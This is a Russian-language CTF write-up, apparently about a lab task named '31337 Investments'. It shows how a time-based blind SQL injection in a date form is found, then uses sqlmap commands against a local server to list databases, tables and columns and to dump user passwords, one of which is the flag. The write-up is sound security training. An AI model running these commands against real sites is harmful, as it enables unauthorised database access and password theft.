Главная страница сайта:
![index](https://leto25e.storage.yandex.net/rdisk/17b1ac1e46280b8842d536a71f3552fb1185d2d08978bc7e57e0f575e8ca8705/inf/D6exFlWeQPS9k_gHeVwmf3kwr7OjakugeWCp79pFmtf0pA-WKW0MPHitDZsdUuNTT44uu2jPrrKQC8BXlI83iQ==?uid=0&filename=2015-05-16%2002-23-19%2031337%20Investments%20-%20Google%20Chrome.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
Видим, что дополнительных cookies (помимо сессии) не передается, GET параметров нет, файла robots.txt нет. Кнопки «Пополнить» и «Вывести» являются пустышками — на сервер данных не отправляется. Самая очевидная точка входа — поле ввода дат для истории счета.

При нажатии «показать» отправляется следующий POST запрос:
`from=...&to=...&history=Показать`

Подставим кавычку в поля to и from – получаем пустую страницу, свидетельствующую о том, что на сайте произошла ошибка.
Теперь от нас требуется раскрутить данную SQL-инъекцию. Запустим sqlmap для автоматизации данного процесса.

Изучаем https://github.com/sqlmapproject/sqlmap/wiki/Usage — там все довольно наглядно.

`python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=123" --forms`

Похоже, что sqlmap вышел на след:
![](https://leto39f.storage.yandex.net/rdisk/3bc4de221457e85f6dbe2e06f1ef2fcf5c13f71750888c33e6bb443068d1e763/inf/AYPHGWH0cednADJQcg5grA-rTnmBFTNjEs50Yhx-o4yX1SNYBsRw1-3VR6gq_fPpe2qO5h-ICWC1R3q2-kzL1g==?uid=0&filename=2015-05-16%2002-39-42%20%D0%90%D0%B4%D0%BC%D0%B8%D0%BD%D0%B8%D1%81%D1%82%D1%80%D0%B0%D1%82%D0%BE%D1%80%20%20C%20%20Windows%20system32%20cmd.exe%20-%20python2%20%20sqlmap.py%20-u%20http%20%20%20127.0.0.1%20ctf%20tasks%20inv%20index.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
Жмем enter, и смотрим дальше:
![](https://leto2g.storage.yandex.net/rdisk/c71efcd26dc7beec5892779d1571a3d6a2cf69c2cbba585f1a703024e7377413/inf/O3KpHUmCZorcSKZqqWk-JJaavBe522RJFf-5H5NVDw9_gKo2HeTRdCtlaLRp7_sDFeyfgDRWR9iawBx4gop2aw==?uid=0&filename=2015-05-16%2002-41-31%20%D0%90%D0%B4%D0%BC%D0%B8%D0%BD%D0%B8%D1%81%D1%82%D1%80%D0%B0%D1%82%D0%BE%D1%80%20%20C%20%20Windows%20system32%20cmd.exe.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
Остальные параметры можно не тестировать, так как форма одна, поля to и from в ней равнозначны, поэтому тестирование второго параметра — трата времени.

Итак, мы нашли слепую Time-based инъекцию.
Sqlmap вообще говоря может найти следующие типы sql инъекций:
Boolean-based blind, Error-based, Union query-based, Stacked queries, Time-based blind.
Почему же он нашел слепую? Остальные выгоднее, так как проще в эксплуатации.
Дело в том, что есть еще поле «Доходность счета». В данном случае можно было обойтись одним SQL запросом, сразу посчитав доходность и вернув транзакции за период. Но, как это часто бывает, здесь выполняется два запроса. И если инъекция проходит в одном из них, второй запрос ломается, а нам отдается пустая страница (так как вывод ошибок отключен).

Что ж, тогда нам остается постепенно бинарным поиском вытягивать информацию из базы данных. Поручим это sqlmap.

`python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL —current-db`

![](https://leto24h.storage.yandex.net/rdisk/b8aace8033553c1752ad7d0f8e40f9f83de1fde8d0a57d7066fce3303bba9e10/inf/cRMnDnDYrZQ5dnsmmuO8wdLChBqEyn6f4RnanqVM2Wdsbmoj9wzUtOo2ZdMGLeh9N0xXvyeJjdUBtFDUJGgSFQ==?uid=0&filename=2015-05-16%2003-00-23%20%D0%90%D0%B4%D0%BC%D0%B8%D0%BD%D0%B8%D1%81%D1%82%D1%80%D0%B0%D1%82%D0%BE%D1%80%20%20C%20%20Windows%20system32%20cmd.exe.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
Узнаем таблицы в текущей базе данных:

`python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL --tables -D sqli`

![](https://leto6h.storage.yandex.net/rdisk/a7a45dd65db02998d2de15b32c65dac1742e8c48bd86b46032661ee7331373f8/inf/gQAvY4Mgbq9537lekY7yrrD7HpLgTb9btSJQwz39d2CAnNBN_b70SZJkwX5mh0RR7aIgElWU3byQ4UE1mIwKuQ==?uid=0&filename=2015-05-16%2003-05-37%20%D0%90%D0%B4%D0%BC%D0%B8%D0%BD%D0%B8%D1%81%D1%82%D1%80%D0%B0%D1%82%D0%BE%D1%80%20%20C%20%20Windows%20system32%20cmd.exe.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
По всей видимости пользователи хранятся в hamsters.

Посмотрим, какие там есть колонки:

`python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL --columns -T hamsters -D sqli`

![](https://leto50g.storage.yandex.net/rdisk/94d13bb35cf990dec2d38bda1217a5643e6bde8ea32c9d8634466e1061e72af0/inf/2WNO52FomWtzOY-xlLK2-oTgqpesGxEfpi15fTPNbai6QlCoL-w78VbnolcrmaBei_9w1YffpPO6xTe_G2mKJg==?uid=0&filename=2015-05-16%2003-15-41%20%D0%90%D0%B4%D0%BC%D0%B8%D0%BD%D0%B8%D1%81%D1%82%D1%80%D0%B0%D1%82%D0%BE%D1%80%20%20C%20%20Windows%20system32%20cmd.exe.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
Найдем пароли:

`python2 sqlmap.py -u http://127.0.0.1/ctf/tasks/inv/index.php --cookie="PHPSESSID=ocdvlorucml5rvqvbct8696427" --forms -p from --dbms=MySQL --dump -C pass -T hamsters -D sqli`

![](https://leto45g.storage.yandex.net/rdisk/808295983e0389bdcc0c04eeaf6592a3941133fdb6667a5dc491332427c4f2a0/inf/8yuEFMX7GNLEF2SgUN3Bh4c3Rvxa_FAdj3kA0F9krgDINSH6wd57I-Ces-uvK47H5uCvs592bj3ctm9orPOszQ==?uid=0&filename=2015-05-16%2003-55-23%20%D0%90%D0%B4%D0%BC%D0%B8%D0%BD%D0%B8%D1%81%D1%82%D1%80%D0%B0%D1%82%D0%BE%D1%80%20%20C%20%20Windows%20system32%20cmd.exe%20-%20python2%20%20sqlmap.py%20-u%20http%20%20%20127.0.0.1%20ctf%20tasks%20inv%20index.png&disposition=inline&hash=&limit=0&content_type=image%2Fpng&tknv=v2&rtoken=22c9b0f794409ec7bdec3f28ce78f66d&force_default=no)
Второй — флаг.